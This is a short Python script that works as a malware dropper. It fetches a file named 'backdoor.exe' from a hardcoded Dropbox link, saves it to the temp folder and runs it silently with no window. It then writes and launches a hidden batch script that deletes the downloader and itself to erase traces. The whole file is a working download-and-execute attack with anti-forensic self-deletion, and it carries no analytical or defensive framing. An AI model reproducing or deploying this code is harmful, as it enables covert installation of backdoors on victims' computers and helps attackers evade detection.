import urllib.request
import subprocess
import os
import tempfile
import sys

def download_and_execute(url):
    try:
        # Step 1: Save payload to temp directory
        temp_dir = tempfile.gettempdir()
        payload_path = os.path.join(temp_dir, "payload.exe")

        # Step 2: Download the file
        urllib.request.urlretrieve(url, payload_path)

        # Step 3: Execute it silently (correct Popen usage)
        subprocess.Popen(
            [payload_path],  # Pass as list
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=subprocess.CREATE_NO_WINDOW
        )

        # Step 4: Create batch script to delete this downloader
        bat_path = os.path.join(temp_dir, "cleanup.bat")
        exe_path = os.path.realpath(sys.argv[0])

        with open(bat_path, "w") as bat_file:
            bat_file.write(f"""@echo off
timeout /t 2 >nul
del "{exe_path}" >nul 2>&1
del "%~f0" >nul 2>&1
""")

        # Step 5: Run cleanup script silently
        subprocess.Popen(
            [bat_path],
            shell=True,
            creationflags=subprocess.CREATE_NO_WINDOW
        )

    except Exception as e:
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    payload_url = "https://www.dropbox.com/scl/fi/ylueaxz3wag40oscscadz/backdoor.exe?rlkey=wpinyr1xc7d7m5f4xgx3ou0qm&st=27woopaa&dl=1"
    download_and_execute(payload_url)
